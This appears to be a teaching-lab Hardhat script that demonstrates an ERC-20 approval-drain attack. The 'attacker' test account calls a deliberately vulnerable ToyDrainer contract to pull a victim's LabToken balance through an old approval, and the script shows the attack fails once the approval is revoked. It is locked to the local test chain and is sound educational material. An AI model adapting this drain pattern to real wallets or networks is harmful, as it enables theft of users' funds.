/**
 * ============================================================================
 * WARNING: EDUCATIONAL TOY ATTACKER SCRIPT — LOCAL TEACHING ONLY!
 * ============================================================================
 * - Works ONLY on the local Hardhat test chain (chainId 31337).
 * - Uses Hardhat's built-in public test account #1 as the toy attacker.
 * - Defaults to Hardhat public test account #0 as the victim (override with
 *   VICTIM_ADDRESS=0x... if you connected a different Hardhat test account).
 * - NEVER use against real users or real networks.
 *
 * Run from /contracts-project:
 *   npx hardhat run scripts/attacker-drain.js --network localhost
 * ============================================================================
 */

const fs = require("fs");
const path = require("path");
const hre = require("hardhat");

async function main() {
  // Safety check: refuse to run anywhere except local Hardhat chainId 31337
  const network = await hre.ethers.provider.getNetwork();
  if (network.chainId !== 31337n) {
    throw new Error(
      `SAFETY STOP: Refusing to run on chainId ${network.chainId}. Local chainId 31337 ONLY.`
    );
  }

  // Load deployed addresses + ABIs written by deploy.js
  const contractsPath = path.resolve(__dirname, "../../frontend/src/contracts.json");
  if (!fs.existsSync(contractsPath)) {
    throw new Error(
      'Missing frontend/src/contracts.json. Run "npm run deploy" first.'
    );
  }

  const contracts = JSON.parse(fs.readFileSync(contractsPath, "utf8"));
  const tokenAddress = contracts?.LabToken?.address;
  const drainerAddress = contracts?.ToyDrainer?.address;

  if (!tokenAddress || !drainerAddress) {
    throw new Error(
      'LabToken or ToyDrainer address missing in contracts.json. Run "npm run deploy".'
    );
  }

  // Hardhat built-in public test accounts:
  // Account #0 = default victim (first account students import into MetaMask)
  // Account #1 = toy attacker
  const [defaultVictim, attacker] = await hre.ethers.getSigners();
  const victimAddress = process.env.VICTIM_ADDRESS
    ? hre.ethers.getAddress(process.env.VICTIM_ADDRESS)
    : defaultVictim.address;

  const labToken = await hre.ethers.getContractAt("LabToken", tokenAddress);
  const toyDrainer = await hre.ethers.getContractAt("ToyDrainer", drainerAddress);

  const balanceBefore = await labToken.balanceOf(victimAddress);
  const allowanceBefore = await labToken.allowance(victimAddress, drainerAddress);
  const drainerBefore = await labToken.balanceOf(drainerAddress);

  console.log("\n=== EDUCATIONAL TOY ATTACKER SCRIPT (LOCAL CHAIN 31337 ONLY) ===");
  console.log("Attacker (Hardhat #1):", attacker.address);
  console.log("Victim address:       ", victimAddress);
  console.log("LabToken address:     ", tokenAddress);
  console.log("ToyDrainer address:   ", drainerAddress);
  console.log("----------------------------------------------------------------");
  console.log(
    "Victim LAB balance BEFORE:    ",
    hre.ethers.formatUnits(balanceBefore, 18),
    "LAB"
  );
  console.log(
    "ToyDrainer LAB balance BEFORE:",
    hre.ethers.formatUnits(drainerBefore, 18),
    "LAB"
  );
  console.log(
    "ToyDrainer allowance BEFORE:  ",
    allowanceBefore >= 10n ** 30n
      ? "UNLIMITED (MaxUint256)"
      : `${hre.ethers.formatUnits(allowanceBefore, 18)} LAB`
  );
  console.log("----------------------------------------------------------------");

  // Case 1: Victim has no LAB tokens yet, even if approval exists
  if (allowanceBefore > 0n && balanceBefore === 0n) {
    console.log(
      "RESULT: ToyDrainer HAS approval, but the victim currently holds 0 LAB."
    );
    console.log(
      'TIP: Click "Claim 1,000 LAB" in the frontend BalancePanel, then re-run this script.'
    );
    return;
  }

  // Determine how much to attempt pulling:
  // - If allowance > 0, pull min(balanceBefore, allowanceBefore)
  // - If allowance === 0, still attempt pulling 1 LAB to prove the contract reverts!
  const amountToPull =
    allowanceBefore === 0n
      ? hre.ethers.parseUnits("1", 18)
      : balanceBefore < allowanceBefore
      ? balanceBefore
      : allowanceBefore;

  console.log(
    `Calling ToyDrainer.pullFunds() from Hardhat #1 for ${hre.ethers.formatUnits(
      amountToPull,
      18
    )} LAB...`
  );

  try {
    // VULNERABLE: Once the victim approved ToyDrainer, ANY caller (here Hardhat #1)
    // can trigger pullFunds() and drain the victim's tokens with zero extra wallet prompts.
    const tx = await toyDrainer
      .connect(attacker)
      .pullFunds(tokenAddress, victimAddress, amountToPull);
    const receipt = await tx.wait();

    const balanceAfter = await labToken.balanceOf(victimAddress);
    const drainerAfter = await labToken.balanceOf(drainerAddress);

    console.log("\nATTACK SUCCEEDED (Vulnerable Approval Exploited)!");
    console.log("Transaction hash:            ", receipt.hash);
    console.log(
      "Victim LAB balance AFTER:    ",
      hre.ethers.formatUnits(balanceAfter, 18),
      "LAB"
    );
    console.log(
      "ToyDrainer LAB balance AFTER:",
      hre.ethers.formatUnits(drainerAfter, 18),
      "LAB"
    );
    console.log(
      "\nNotice the victim never signed a second transaction — the old approve() was enough."
    );
  } catch (err) {
    // FIX: When allowance is 0 (revoked or never granted to ToyDrainer), ERC20 transferFrom reverts.
    console.log("\nATTACK BLOCKED (Transaction Reverted)!");
    console.log(
      "Reason:",
      err?.shortMessage || err?.message || "Insufficient ERC-20 allowance"
    );
    console.log(
      "Because ToyDrainer has 0 LAB allowance, it cannot pull funds from the victim."
    );
  }
}

main().catch((error) => {
  console.error(error);
  process.exitCode = 1;
});
